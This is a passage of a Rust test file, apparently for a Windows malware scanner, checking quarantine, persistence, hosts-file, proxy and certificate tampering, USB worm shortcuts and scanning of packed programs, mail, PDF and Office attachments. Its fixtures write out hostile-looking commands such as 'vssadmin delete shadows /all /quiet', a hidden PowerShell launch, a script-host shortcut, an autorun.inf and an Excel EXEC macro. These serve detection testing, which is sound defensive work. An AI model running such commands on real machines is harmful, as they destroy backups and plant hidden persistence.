    let (found, peak) = std::thread::scope(|s| {
        let peak = s.spawn(|| { let mut m = 0; while !done.load(std::sync::atomic::Ordering::Relaxed) { m = m.max(ram_mb()); std::thread::sleep(std::time::Duration::from_millis(50)); } m });
        let found = engine::scan_memory(&progs, &sigs, &AtomicBool::new(false));
        done.store(true, std::sync::atomic::Ordering::Relaxed);
        (found, peak.join().unwrap())
    });
    println!("memory scan of {} programs in {:?}, ram {before} MB, peak {peak} MB", progs.len(), t0.elapsed());
    for f in found {
        println!("  {} {} {}", f.kind, f.name, f.path);
    }
}

#[test]
fn quarantine_stops_program_and_its_autostart() {
    let d = tmp();
    let exe = d.join("evil.exe");
    std::fs::copy(std::env::var("SystemRoot").unwrap() + r"\System32\ping.exe", &exe).unwrap();
    let mut child = std::process::Command::new(&exe).args(["-n", "60", "127.0.0.1"])
        .stdout(std::process::Stdio::null()).spawn().unwrap();
    let name = format!("spiny-test-{}", std::process::id());
    let run = r"Software\Microsoft\Windows\CurrentVersion\Run";
    sys::add_autostart("HKCU", run, &name, &format!("\"{}\" -silent", exe.display()));
    std::thread::sleep(std::time::Duration::from_millis(300));
    let q = d.join("q");
    let qid = store::quarantine(&exe.to_string_lossy(), "Test", &q).unwrap();
    assert!(!exe.exists());
    assert!(child.try_wait().unwrap().is_some() || child.wait().is_ok()); // stopped
    assert!(!sys::autostart_entries().iter().any(|e| e.2 == name));
    store::restore(&qid, &q, &d.join("ignore.json")).unwrap();
    assert!(exe.exists());
    let back = sys::autostart_entries().into_iter().any(|e| e.2 == name);
    sys::remove_autostart_of(&exe); // clean up before asserting
    assert!(back);
}

/// Where the RAM of the ClamAV rule set goes: 50k converted rules as they are, with a trivial condition, and
/// with short names. Run by hand: cargo test --release clam_rule_ram -- --ignored --nocapture
#[test]
#[ignore]
fn clam_rule_ram() {
    let (src, _, _) = crate::clamyara::convert(&store::data_dir().join("clamav")).unwrap();
    let pick = std::env::var("SPINY_PICK").unwrap_or_default(); // "regex", "wide", or empty for the first rules
    let lines: Vec<&str> = src.lines().skip(1).filter(|l| match pick.as_str() {
        "regex" => l.contains("/s "), "wide" => l.contains(" wide") && !l.contains("/s "), _ => true,
    }).take(50_000).collect();
    let variants: [(&str, Box<dyn Fn(&str) -> String>); 3] = [
        ("as converted", Box::new(|l: &str| l.to_string())),
        ("condition = any of them", Box::new(|l: &str| format!("{} condition: any of them }}", &l[..l.find("condition:").unwrap()]))),
        ("no meta", Box::new(|l: &str| { let a = l.find("meta:").unwrap(); let b = l.find("strings:").unwrap(); format!("{}{}", &l[..a], &l[b..]) })),
    ];
    for (name, f) in variants {
        let text: String = lines.iter().map(|l| f(l) + "\n").collect();
        let (rules, _) = update::compile_rules(&format!("import \"pe\"\n{text}"));
        let bytes = rules.serialize().unwrap();
        drop(rules);
        let before = ram_mb();
        let r = yara_x::Rules::deserialize(&bytes).unwrap();
        let loaded = ram_mb();
        let s = yara_x::Scanner::new(&r);
        println!("{name}: {} rules, file {} MB, loaded +{} MB, scanner +{} MB", r.iter().len(), bytes.len() >> 20, loaded - before, ram_mb() - loaded);
        drop(s);
    }
}

/// All converted ClamAV rules split into N separately compiled sets: total RAM and scan time of 300 files.
/// Run by hand: SPINY_SHARDS=4 cargo test --release clam_shards -- --ignored --nocapture
#[test]
#[ignore]
fn clam_shards() {
    let n: usize = std::env::var("SPINY_SHARDS").map_or(1, |v| v.parse().unwrap());
    let (src, _, _) = crate::clamyara::convert(&store::data_dir().join("clamav")).unwrap();
    let lines: Vec<&str> = src.lines().skip(1).collect();
    let per = lines.len().div_ceil(n);
    let blobs: Vec<Vec<u8>> = lines.chunks(per).map(|c| {
        let text: String = c.iter().map(|l| format!("{l}\n")).collect();
        update::compile_rules(&format!("import \"pe\"\n{text}")).0.serialize().unwrap()
    }).collect();
    let before = ram_mb();
    let sets: Vec<yara_x::Rules> = blobs.iter().map(|b| yara_x::Rules::deserialize(b).unwrap()).collect();
    let loaded = ram_mb();
    let mut scanners: Vec<yara_x::Scanner> = sets.iter().map(yara_x::Scanner::new).collect();
    let files: Vec<Vec<u8>> = walkdir::WalkDir::new(r"C:\Program Files\Git").into_iter().flatten().filter(|e| e.file_type().is_file())
        .filter_map(|e| std::fs::read(e.path()).ok()).filter(|d| d.len() < 32 << 20).take(300).collect();
    let t = std::time::Instant::now();
    let hits: usize = files.iter().map(|d| scanners.iter_mut().map(|s| s.scan(d).map_or(0, |r| r.matching_rules().len())).sum::<usize>()).sum();
    println!("{n} shards: files {} MB, loaded +{} MB, scanners +{} MB, 300 files in {:?}, {hits} hits",
             blobs.iter().map(|b| b.len()).sum::<usize>() >> 20, loaded - before, ram_mb() - loaded, t.elapsed());
}

#[test]
fn persistence_entries() {
    let d = tmp();
    let exe = d.join("updater.exe");
    std::fs::write(&exe, b"MZ unsigned").unwrap();
    let p = |source: &str, command: String, alarm| sys::Persist { source: source.into(), command, alarm };
    let entries = [
        p("Scheduled task \\Updater", format!("\"{}\" /silent", exe.display()), None),
        p("Scheduled task \\Cleanup", "cmd.exe /c vssadmin delete shadows /all /quiet".into(), None),
        p("WMI subscription Evil", "powershell -w hidden -c calc".into(), Some(("suspicious", "WMI event subscription runs a command"))),
        p("Scheduled task \\Normal", r"C:\Windows\System32\defrag.exe -c".into(), None),
        p("Scheduled task \\ChromeTask", r"cmd /c start chrome --load-extension=C:\Users\x\AppData\Local\ext".into(), None),
    ];
    let mut got: Vec<(String, String)> = engine::persistence_findings(&entries, &HashSet::new()).into_iter().map(|f| (f.kind.to_string(), f.name)).collect();
    got.sort();
    assert_eq!(got, [
        ("suspicious".into(), "Suspicious script: Hidden PowerShell window (WMI subscription Evil)".into()),
        ("suspicious".into(), "Suspicious script: Starts the browser with a hidden extension (Scheduled task \\ChromeTask)".into()),
        ("suspicious".into(), "Unsigned program starts with Windows from a user folder (Scheduled task \\Updater)".into()),
        ("suspicious".into(), "WMI event subscription runs a command: powershell -w hidden -c calc (WMI subscription Evil)".into()),
        ("threat".into(), "Script: Deletes shadow copies (ransomware) (Scheduled task \\Cleanup)".into()),
    ]);
}

/// What the persistence checks list on this PC. Run by hand: cargo test --release persistence_on_this_pc -- --ignored --nocapture
#[test]
#[ignore]
fn persistence_on_this_pc() {
    let t = std::time::Instant::now();
    let reg = sys::persistence_registry();
    let reg_time = t.elapsed();
    let tasks = sys::persistence_tasks();
    println!("registry: {} entries in {reg_time:?}, tasks+WMI: {} entries in {:?}", reg.len(), tasks.len(), t.elapsed() - reg_time);
    let all: Vec<_> = reg.into_iter().chain(tasks).collect();
    let files: HashSet<PathBuf> = all.iter().flat_map(|e| sys::files_in_command(&e.command)).collect();
    println!("{} distinct files", files.len());
    let home = std::env::var("USERPROFILE").unwrap().to_lowercase();
    for e in all.iter().filter(|e| sys::files_in_command(&e.command).iter().any(|f| f.to_string_lossy().to_lowercase().starts_with(&home))) {
        println!("  in user folder: {} -> {}", e.source, e.command);
    }
    for f in engine::persistence_findings(&all, &HashSet::new()) {
        println!("  {} {} {}", f.kind, f.name, f.path);
    }
    // extra quick-scan cost of checking those files: first scan, then with the cache warm
    let s = update::load_sigs(&store::data_dir(), false);
    let dir = tmp();
    let cache = Cache::open(&dir.join("c.redb")).unwrap();
    for pass in ["cold", "warm"] {
        let t = std::time::Instant::now();
        engine::scan(files.iter().cloned(), &s, Some(&cache), &HashSet::new(), &AtomicBool::new(false), |_, _| {}, |f| println!("  scan: {} {} {}", f.kind, f.name, f.path));
        println!("{pass} scan of {} files: {:?}", files.len(), t.elapsed());
    }
}

#[test]
fn hosts_file_redirects() {
    let text = "# comment\n127.0.0.1 localhost\n0.0.0.0 ads.doubleclick.net tracker.example  # ad-block list\n\
                0.0.0.0 www.kaspersky.com\n10.1.2.3 accounts.google.com\n10.1.2.3 nas.home\n203.0.113.9 online.mybank.example\n\
                0.0.0.0 mybank.example\n";
    let got: Vec<(String, String)> = engine::hosts_findings(text, "hosts").into_iter().map(|f| (f.name, f.path)).collect();
    assert_eq!(got, [
        ("Hosts file redirects www.kaspersky.com to 0.0.0.0".into(), "hosts line 4".into()),
        ("Hosts file redirects accounts.google.com to 10.1.2.3".into(), "hosts line 5".into()),
        ("Hosts file redirects online.mybank.example to 203.0.113.9".into(), "hosts line 7".into()),
    ]);
}

#[test]
fn tampering_policies_proxy_and_user_root_certificate() {
    use windows_sys::Win32::Security::Cryptography::*;
    use windows_sys::Win32::System::Registry::*;
    let test = r"Software\SpinykitTest\";
    let set = |path: &str, name: &str, kind: u32, data: &[u8]| unsafe {
        assert_eq!(RegSetKeyValueW(HKEY_CURRENT_USER, sys::wide(format!("{test}{path}")).as_ptr(), sys::wide(name).as_ptr(), kind,
                                   data.as_ptr() as _, data.len() as u32), 0);
    };
    let wide_bytes = |s: &str| sys::wide(s).iter().flat_map(|c| c.to_le_bytes()).collect::<Vec<u8>>();
    set(r"Software\Microsoft\Windows\CurrentVersion\Policies\System", "DisableTaskMgr", REG_DWORD, &1u32.to_le_bytes());
    set(r"Software\Microsoft\Windows\CurrentVersion\Policies\System", "DisableRegistryTools", REG_DWORD, &0u32.to_le_bytes());
    let inet = r"Software\Microsoft\Windows\CurrentVersion\Internet Settings";
    set(inet, "ProxyEnable", REG_DWORD, &1u32.to_le_bytes());
    set(inet, "ProxyServer", REG_SZ, &wide_bytes("127.0.0.1:8888"));
    // a self-signed root in a throwaway user store (adding one to the real Root store asks the user first)
    const CERT: &str = "308201983082013fa0030201020214421b2961c1ad7f83eb430a03238bf121aab9e072300a06082a8648ce3d04030230223120301e06035504030c175370696e796b69742054657374204d49544d20526f6f74301e170d3236313132373139343330385a170d3336313132343139343330385a30223120301e06035504030c175370696e796b69742054657374204d49544d20526f6f743059301306072a8648ce3d020106082a8648ce3d030107034200049ec1c252d7e4f648def6a3bb84bd9f9a6a4771fd924fdb8655b50831c278c168563ce9b47891d076886f4ae941fddfab4bda1479ad3ef8e30a7918ac9e3c6714a3533051301d0603551d0e04160414a6f192844ec8f7ca7dd641be085bdbc6ac846211301f0603551d23041830168014a6f192844ec8f7ca7dd641be085bdbc6ac846211300f0603551d130101ff040530030101ff300a06082a8648ce3d04030203470030440220370326d74e18c98926eb9fdbe6c639915a1c5c31c5868482c6481cd0ab2a916c022072c81a3ac61139b8d5a78d087e1103efad79031e8a118be86f8101f871e96502";
    let der = hex::decode(CERT).unwrap();
    let store_name = "SpinykitTestRoot";
    unsafe {
        let s = CertOpenStore(CERT_STORE_PROV_SYSTEM_REGISTRY_W, 0, 0, CERT_SYSTEM_STORE_CURRENT_USER, sys::wide(store_name).as_ptr() as _);
        assert!(!s.is_null());
        assert!(CertAddEncodedCertificateToStore(s, X509_ASN_ENCODING, der.as_ptr(), der.len() as u32, CERT_STORE_ADD_REPLACE_EXISTING, std::ptr::null_mut()) != 0);
        CertCloseStore(s, 0);
    }
    let d = tmp();
    std::fs::write(d.join("hosts"), "127.0.0.1 localhost\n").unwrap();
    let found = engine::tamper_findings(&d.join("hosts"), test, store_name);
    unsafe {
        RegDeleteTreeW(HKEY_CURRENT_USER, sys::wide(r"Software\SpinykitTest").as_ptr());
        RegDeleteTreeW(HKEY_CURRENT_USER, sys::wide(format!(r"Software\Microsoft\SystemCertificates\{store_name}")).as_ptr());
    }
    // HKLM is read as it is on this PC; only what the test planted is checked
    let mut got: Vec<String> = found.iter().filter(|f| f.path.contains("SpinykitTest") || f.path.starts_with("Certificate"))
        .map(|f| format!("{} {}", f.kind, f.name)).collect();
    got.sort();
    assert_eq!(got, [
        "suspicious Root certificate added for this user: Spinykit Test MITM Root",
        "suspicious Task Manager disabled by policy",
        "suspicious Web traffic goes through proxy 127.0.0.1:8888",
    ], "{found:?}");
}

/// What the tampering checks list on this PC. Run by hand: cargo test --release tamper_on_this_pc -- --ignored --nocapture
#[test]
#[ignore]
fn tamper_on_this_pc() {
    let hosts = PathBuf::from(std::env::var("SystemRoot").unwrap()).join(r"System32\drivers\etc\hosts");
    let t0 = std::time::Instant::now();
    let found = engine::tamper_findings(&hosts, "", "Root");
    println!("tamper checks in {:?}: {} findings", t0.elapsed(), found.len());
    for f in found {
        println!("  {} {} {}", f.kind, f.name, f.path);
    }
}

#[test]
fn free_ram_is_measured() {
    let mb = sys::free_ram_mb();
    assert!(mb > 0 && mb < 1 << 24, "{mb}");
}

#[test]
fn usb_drive_root() {
    let root = tmp();
    std::fs::create_dir(root.join("Photos")).unwrap();
    let hide = sys::wide(root.join("Photos"));
    assert!(unsafe { windows_sys::Win32::Storage::FileSystem::SetFileAttributesW(hide.as_ptr(), 2) } != 0);
    let lnk: Vec<u8> = r"C:\Windows\System32\cmd.exe /c start wscript ..\x.vbs & explorer Photos".encode_utf16().flat_map(|c| c.to_le_bytes()).collect();
    std::fs::write(root.join("Photos.lnk"), &lnk).unwrap();
    std::fs::write(root.join("Readme.lnk"), &lnk).unwrap();
    std::fs::write(root.join("autorun.inf"), "[autorun]\r\nopen=setup.exe\r\nicon=setup.exe,0\r\n").unwrap();
    std::fs::create_dir(root.join("Docs")).unwrap();
    std::fs::write(root.join("Docs/notes.txt"), "hello").unwrap();
    std::fs::write(root.join("Docs/bad.exe"), BAD).unwrap();
    let mut got: Vec<(String, String)> = engine::drive_findings(&root).into_iter()
        .map(|f| (f.name, f.path.rsplit('\\').next().unwrap().to_string())).collect();
    got.sort();
    assert_eq!(got, [
        ("Shortcut on the drive runs a script host".into(), "Readme.lnk".into()),
        ("USB worm: shortcut stands in for a hidden folder".into(), "Photos.lnk".into()),
        ("autorun.inf starts a program: setup.exe".into(), "autorun.inf".into()),
    ]);
    // the normal checks only see programs, scripts, shortcuts and documents
    let mut files: Vec<String> = engine::drive_files(&root).map(|p| p.file_name().unwrap().to_string_lossy().into()).collect();
    files.sort();
    assert_eq!(files, ["Photos.lnk", "Readme.lnk", "bad.exe"]);
    let mut mask = 0;
    assert!(!sys::new_drives(&mut mask).is_empty()); // C: at least
    assert!(sys::new_drives(&mut mask).is_empty()); // nothing new since
}

#[test]
fn only_fixed_disks_are_memory_mapped() {
    let windows = PathBuf::from(std::env::var("SystemRoot").unwrap()).join("notepad.exe");
    assert!(!sys::can_vanish(&windows));
    assert!(sys::can_vanish(Path::new(r"\\server\share\x.exe")));
    assert!(sys::can_vanish(Path::new(r"\\?\UNC\server\share\x.exe")));
}

#[test]
fn upx_packed_program_is_scanned_unpacked() {
    let d = tmp();
    // packed, the marker is there once; only unpacking (a 12-byte copy) makes "SPINY_MARKERSPINY_MARKER"
    let packed = crate::unpack::nrv2b_pack(b"MZ..SPINY_MARKER", &[(12, 12)]);
    let mut pe = tiny_pe(&[("UPX0", 0xE000_0080, vec![]), ("UPX1", 0xE000_0040, packed.clone())], 1, &[]);
    let mut head = b"UPX!\x0d\x09\x02\x08".to_vec(); // magic, version, format, method 2 (NRV2B), level
    head.extend([0; 8]);
    head.extend(28u32.to_le_bytes()); // unpacked size
    head.extend((packed.len() as u32).to_le_bytes());
    pe[0x300..0x300 + head.len()].copy_from_slice(&head);
    std::fs::write(d.join("packed.exe"), &pe).unwrap();
    let s = sigs(Some(r#"rule Spiny_Twice { strings: $a = "SPINY_MARKERSPINY_MARKER" condition: $a }"#));
    let found = run(&d, &s, None, &HashSet::new());
    assert!(found.contains(&t("threat", "YARA: Spiny_Twice (inside UPX-packed code)", "packed.exe")), "{found:?}");
}

#[test]
fn package_folders_and_weak_yara_rules_are_gentle() {
    let d = tmp();
    let pkg = d.join(r"node_modules\core-js\modules");
    std::fs::create_dir_all(&pkg).unwrap();
    std::fs::write(pkg.join("es.array.zip.js"), b"module.exports = 1;").unwrap();
    std::fs::write(pkg.join("reinstall_win.ps1"), b"$wc.Downloadfile($url, $msi)\r\nStart-Process msiexec.exe -Wait").unwrap();
    std::fs::write(pkg.join("evil.ps1"), b"vssadmin delete shadows /all /quiet").unwrap();
    std::fs::write(d.join("loose.ps1"), b"vssadmin delete shadows /all /quiet").unwrap();
    std::fs::write(d.join("obf.ps1"), b"xx SPINY_WEAK xx").unwrap();
    let s = sigs(Some(r#"rule Weak_Test { meta: score = 60 strings: $a = "SPINY_WEAK" condition: $a }"#));
    assert_eq!(run(&d, &s, None, &HashSet::new()), [
        t("suspicious", "Script: Deletes shadow copies (ransomware)", "node_modules/core-js/modules/evil.ps1"),
        t("suspicious", "Suspicious YARA: Weak_Test", "obf.ps1"),
        t("threat", "Script: Deletes shadow copies (ransomware)", "loose.ps1"),
    ]);
}

#[test]
fn notifications_are_capped_and_removable() {
    let d = tmp();
    let f = d.join("notifications.json");
    for i in 0..4 {
        store::add_notes(&f, &[serde_json::json!(["threat", format!("n{i}"), "x.exe"])], 3).unwrap();
    }
    let notes = store::read_json(&f);
    let names: Vec<&str> = notes.as_array().unwrap().iter().map(|n| n["name"].as_str().unwrap()).collect();
    assert_eq!(names, ["n1", "n2", "n3"]); // oldest dropped
    store::remove_notes(&f, Some(&[notes[0]["id"].clone()])).unwrap();
    assert_eq!(store::read_json(&f).as_array().unwrap().len(), 2);
    store::remove_notes(&f, None).unwrap();
    assert!(store::read_json(&f).as_array().unwrap().is_empty());
}

#[test]
fn text_signatures_scan_the_normalized_copy() {
    let d = tmp();
    std::fs::write(d.join("x.bat"), b"@echo off\r\nSET   KEL=1").unwrap();
    let mut s = sigs(None);
    s.norm = Some(yara_x::compile(crate::clamyara::ndb_rule("Txt.Test-1:7:*:736574206b656c3d", 1).unwrap().as_str()).unwrap());
    assert_eq!(run(&d, &s, None, &HashSet::new()), [t("threat", "ClamAV: Txt.Test-1", "x.bat")]);
}

#[test]
fn yara_sees_decoded_script_payloads() {
    let d = tmp();
    // "SPINY_TEST_MARKER_42" in base64, inside an otherwise harmless script
    std::fs::write(d.join("loader.ps1"), b"$p = [Convert]::FromBase64String('U1BJTllfVEVTVF9NQVJLRVJfNDI=')").unwrap();
    let rule = r#"rule Test_Marker { strings: $a = "SPINY_TEST_MARKER_42" condition: $a }"#;
    assert_eq!(run(&d, &sigs(Some(rule)), None, &HashSet::new()), [t("threat", "YARA: Test_Marker (decoded)", "loader.ps1")]);
}

#[test]
fn mail_attachments_are_scanned_like_archive_members() {
    let d = tmp();
    let zip = zip_bytes(&[("inner.exe", b"MZ fake SPINY_ATTACHMENT_MARK")]);
    let b64 = |b: &[u8]| {
        const A: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        let mut s = String::new();
        for c in b.chunks(3) {
            let n = c.iter().enumerate().fold(0u32, |n, (i, &x)| n | (x as u32) << (16 - 8 * i));
            for k in 0..4 { s.push(if k <= c.len() { A[(n >> (18 - 6 * k) & 63) as usize] as char } else { '=' }) }
        }
        s
    };
    let mail = format!("From: billing@example.com\r\nSubject: Invoice\r\nContent-Type: multipart/mixed; boundary=\"b1\"\r\n\r\n\
--b1\r\nContent-Type: text/plain\r\n\r\nSee attached.\r\n\
--b1\r\nContent-Type: application/octet-stream; name=\"invoice.exe\"\r\nContent-Transfer-Encoding: base64\r\n\r\n\
TVogZmFrZSBTUElOWV9BVFRBQ0hNRU5UX01BUks=\r\n\
--b1\r\nContent-Type: application/zip\r\nContent-Disposition: attachment; filename=\"docs.zip\"\r\nContent-Transfer-Encoding: base64\r\n\r\n{}\r\n\
--b1--\r\n", b64(&zip));
    std::fs::write(d.join("x.eml"), mail).unwrap();
    let rule = r#"rule Spiny_Att { strings: $a = "SPINY_ATTACHMENT_MARK" condition: $a }"#;
    assert_eq!(run(&d, &sigs(Some(rule)), None, &HashSet::new()), [
        t("threat", "YARA: Spiny_Att", "x.eml > docs.zip > inner.exe"),
        t("threat", "YARA: Spiny_Att", "x.eml > invoice.exe"),
    ]);
}

#[test]
fn mail_signatures_see_the_decoded_text() {
    let d = tmp();
    // "Click here now" only exists once quoted-printable is undone
    std::fs::write(d.join("m.eml"), b"From: a@example.com\r\nContent-Type: text/plain\r\nContent-Transfer-Encoding: quoted-printable\r\n\r\n\
Cl=69ck   here=\r\n now").unwrap();
    let mut s = sigs(None);
    s.norm = Some(yara_x::compile(crate::clamyara::ndb_rule("Email.Test-1:4:*:636c69636b2068657265206e6f77", 1).unwrap().as_str()).unwrap());
    assert_eq!(run(&d, &s, None, &HashSet::new()), [t("threat", "ClamAV: Email.Test-1", "m.eml")]);
}

#[test]
fn newsletter_mail_stays_clean() {
    let d = tmp();
    let mail = "Return-Path: <news@shop.example>\r\nFrom: Shop <news@shop.example>\r\nSubject: =?utf-8?Q?Week=E2=80=99s_deals?=\r\n\
MIME-Version: 1.0\r\nList-Unsubscribe: <https://shop.example/u?id=1>\r\nContent-Type: multipart/related; boundary=\"r\"\r\n\r\n\
--r\r\nContent-Type: multipart/alternative; boundary=\"a\"\r\n\r\n\
--a\r\nContent-Type: text/plain; charset=utf-8\r\nContent-Transfer-Encoding: quoted-printable\r\n\r\n\
This week: 20% off shoes =E2=80=93 shop now at https://shop.example/?utm_source=3Dmail\r\nUnsubscribe: https://shop.e=\r\nxample/u\r\n\
--a\r\nContent-Type: text/html; charset=utf-8\r\nContent-Transfer-Encoding: quoted-printable\r\n\r\n\
<!DOCTYPE html><html><head><style>body{font-family:Arial}</style><!--[if mso]><xml><o:OfficeDocumentSettings/></xml><![endif]--></head>\r\n\
<body><table width=3D\"600\"><tr><td><img src=3D\"cid:logo\" alt=3D\"Shop\">&nbsp;<a href=3D\"https://shop.example/?a=3D1&amp;b=3D2\">Shop now &raquo;</a>\r\n\
<img src=3D\"https://t.shop.example/open.gif\" width=3D\"1\" height=3D\"1\"></td></tr></table></body></html>\r\n\
--a--\r\n\
--r\r\nContent-Type: image/png; name=\"logo.png\"\r\nContent-ID: <logo>\r\nContent-Transfer-Encoding: base64\r\n\r\n\
iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==\r\n\
--r--\r\n";
    std::fs::write(d.join("news.eml"), mail).unwrap();
    assert_eq!(run(&d, &sigs(None), None, &HashSet::new()), []);
}

#[test]
fn container_signatures_check_archive_members_only() {
    let d = tmp();
    let member = b"dex\n035 http://evil.test/check.php?id=";
    std::fs::write(d.join("app.apk"), zip_bytes(&[("classes.dex", member)])).unwrap();
    std::fs::write(d.join("classes.dex"), member).unwrap(); // the same bytes on their own: not this rule's job
    let rule = crate::clamyara::ldb_rule("Andr.Test-1;Engine:51-255,Container:CL_TYPE_ZIP,Target:0;0&1;0:646578;687474703a2f2f6576696c2e74657374", 1).unwrap();
    assert!(rule.starts_with("rule member_"));
    let mut s = sigs(None);
    s.member = Some(yara_x::compile(rule.as_str()).unwrap());
    assert_eq!(run(&d, &s, None, &HashSet::new()), [t("threat", "ClamAV: Andr.Test-1", "app.apk > classes.dex")]);
}

#[test]
fn pdf_streams_and_attachments_are_scanned() {
    use crate::docs::tests::flate_obj;
    let d = tmp();
    let mut pdf = b"%PDF-1.7\n3 0 obj\n<</Type/Filespec/F(notes.txt)/EF<</F 5 0 R>>>>\nendobj\n".to_vec();
    pdf.extend(flate_obj(4, "", b"BT (SPINY_TEST_MARKER_42) Tj ET"));
    pdf.extend(flate_obj(5, "/Type/EmbeddedFile", BAD));
    std::fs::write(d.join("x.pdf"), &pdf).unwrap();
    let rule = r#"rule Test_Marker { strings: $a = "SPINY_TEST_MARKER_42" condition: $a }"#;
    assert_eq!(run(&d, &sigs(Some(rule)), None, &HashSet::new()),
               [t("threat", "Test-Bad", "x.pdf > notes.txt"), t("threat", "YARA: Test_Marker (inside PDF)", "x.pdf")]);
}

#[test]
fn onenote_attachments_are_scanned() {
    let d = tmp();
    let mut one = b"\xe4\x52\x5c\x7b\x8c\xd8\xa7\x4d".to_vec();
    one.extend(vec![0; 100]);
    one.extend(b"\xe7\x16\xe3\xbd\x65\x26\x11\x45\xa4\xc4\x8d\x4d\x0b\x7a\x9e\xac");
    one.extend((BAD.len() as u64).to_le_bytes());
    one.extend([0; 12]);
    one.extend(BAD);
    std::fs::write(d.join("x.one"), &one).unwrap();
    assert_eq!(run(&d, &sigs(None), None, &HashSet::new()), [t("threat", "Test-Bad", "x.one > embedded1.bin")]);
}

/// Writes a sealed body-rule set with one test rule into SPINY_OUT, for end-to-end checks of the deep (child) paths.
/// Run by hand: SPINY_OUT=<dir> cargo test --release make_test_body_rules -- --ignored
#[test]
#[ignore]
fn make_test_body_rules() {
    let dir = PathBuf::from(std::env::var("SPINY_OUT").unwrap());
    let rules = yara_x::compile(r#"rule clam_1 { meta: clam = "Test.LateCheck" strings: $a = "SPINY_LATE_MARKER_7781" condition: $a }"#).unwrap();
    std::fs::write(dir.join("body-0.yrx"), update::seal(&rules).unwrap()).unwrap();
}

/// A manual scan loads ClamAV's body rules in-process: their memory must go back once the scan drops them.
/// Run by hand with --ignored --nocapture (needs the real signatures).
#[test]
#[ignore]
fn deep_scan_memory_comes_back() {
    let before = ram_mb();
    let sigs = update::load_sigs(&store::data_dir(), true);
    let loaded = ram_mb();
    let dir = PathBuf::from(std::env::var("SPINY_SCAN").unwrap_or_else(|_| r"C:\Program Files\Git\usr\bin".into()));
    let mut n = 0;
    engine::scan(engine::walk(vec![dir]), &sigs, None, &HashSet::new(), &std::sync::atomic::AtomicBool::new(false), |_, _| n += 1, |_| {});
    println!("scanned {n} files, ram {} MB", ram_mb());
    drop(sigs);
    let dropped = ram_mb();
    println!("before {before} MB, loaded {loaded} MB, dropped {dropped} MB");
    assert!(dropped < before + 100, "{dropped} MB kept after the scan");
}

#[test]
fn ole_streams_are_scanned_as_members() {
    use crate::docs::tests::cfb;
    let d = tmp();
    let marker = b"SPINY ole marker";
    std::fs::write(d.join("x.doc"), cfb(&[("WordDocument", marker), ("Payload", BAD)])).unwrap();
    // an OLE object embedded in a docx is opened too
    std::fs::write(d.join("y.docx"), zip_bytes(&[("word/embeddings/oleObject1.bin", &cfb(&[("Ole10Native", BAD)]))])).unwrap();
    let rule = crate::clamyara::ldb_rule("Doc.Test-1;Engine:51-255,Container:CL_TYPE_MSOLE2,Target:0;0;5350494e59206f6c65206d61726b6572", 1).unwrap();
    let mut s = sigs(None);
    s.member = Some(yara_x::compile(rule.as_str()).unwrap());
    assert_eq!(run(&d, &s, None, &HashSet::new()), [
        t("threat", "ClamAV: Doc.Test-1", "x.doc > WordDocument"),
        t("threat", "Test-Bad", "x.doc > Payload"),
        t("threat", "Test-Bad", "y.docx > word/embeddings/oleObject1.bin > Ole10Native"),
    ]);
}

#[test]
fn clean_doc_and_msi_stay_clean() {
    use crate::docs::tests::cfb;
    let d = tmp();
    let doc = cfb(&[("\u{1}CompObj", b"\x01\0\xfe\xffMicrosoft Word-Dokument\0"), ("WordDocument", &[0xec, 0xa5, 0xc1, 0, 0x41, 0, 0x09, 4]), ("1Table", &[0; 5000])]);
    std::fs::write(d.join("letter.doc"), doc).unwrap();
    // MSI stream names are packed ("\u{4840}..." = "!_Tables"); a custom-action DLL is an ordinary program
    let msi = cfb(&[("\u{4840}\u{3f7f}\u{4164}\u{422f}\u{4836}", b"Property\0File\0"), ("\u{5}SummaryInformation", b"Installer"), ("Binary.Setup", b"MZ\x90\0clean helper")]);
    std::fs::write(d.join("setup.msi"), msi).unwrap();
    let rule = crate::clamyara::ldb_rule("Doc.Test-1;Engine:51-255,Container:CL_TYPE_MSOLE2,Target:0;0;5350494e59206f6c65206d61726b6572", 1).unwrap();
    let mut s = sigs(None);
    s.member = Some(yara_x::compile(rule.as_str()).unwrap());
    assert!(run(&d, &s, None, &HashSet::new()).is_empty());
}

#[test]
fn seven_zip_members_get_container_signatures() {
    let (d, src) = (tmp(), tmp());
    std::fs::write(src.join("m.bin"), b"SPINY 7z marker").unwrap();
    bsdtar(&d.join("p.7z"), &["--format=7zip"], &src, "m.bin");
    bsdtar(&d.join("p.zip"), &["--format=zip"], &src, "m.bin");
    let rule = crate::clamyara::ldb_rule("Arc.Test-1;Engine:51-255,Container:CL_TYPE_7Z,Target:0;0;5350494e5920377a206d61726b6572", 1).unwrap();
    let mut s = sigs(None);
    s.member = Some(yara_x::compile(rule.as_str()).unwrap());
    assert_eq!(run(&d, &s, None, &HashSet::new()), [t("threat", "ClamAV: Arc.Test-1", "p.7z > m.bin")]);
}

#[test]
fn excel4_macro_sheets_in_xlsm_and_xlsb() {
    let d = tmp();
    let sheet = b"<?xml version=\"1.0\"?><xm:macrosheet><sheetData><row><c r=\"A1\"><f>EXEC(\"calc.exe\")</f></c></row></sheetData></xm:macrosheet>";
    std::fs::write(d.join("a.xlsm"), zip_bytes(&[("xl/workbook.xml", b"<workbook/>"), ("xl/macrosheets/sheet1.xml", sheet)])).unwrap();
    // xlsb: binary formula, ptgFuncVar REGISTER
    std::fs::write(d.join("b.xlsb"), zip_bytes(&[("xl/macrosheets/sheet1.bin", &[0, 0, 0x42, 4, 149, 0, 0])])).unwrap();
    std::fs::write(d.join("c.xlsm"), zip_bytes(&[("xl/macrosheets/sheet1.xml", b"<?xml version=\"1.0\"?><xm:macrosheet><f>SUM(A1:A3)</f></xm:macrosheet>")])).unwrap();
    // an ordinary workbook with formulas stays clean
    std::fs::write(d.join("d.xlsx"), zip_bytes(&[("xl/worksheets/sheet1.xml", b"<worksheet><c><f>SUM(A1:A3)</f></c></worksheet>")])).unwrap();
    assert_eq!(run(&d, &sigs(None), None, &HashSet::new()), [
        t("suspicious", "Office file with macros", "c.xlsm"),
        t("threat", crate::docs::XLM_EXEC, "a.xlsm"),
        t("threat", crate::docs::XLM_EXEC, "b.xlsb"),
    ]);
}

#[test]
fn rtf_html_and_udf_members_are_scanned() {
    use crate::docs::tests::{package, rtf_object, smuggling_page, udf};
    let d = tmp();
    std::fs::write(d.join("a.rtf"), rtf_object("Package", &package("notes.txt", BAD), "\n")).unwrap();
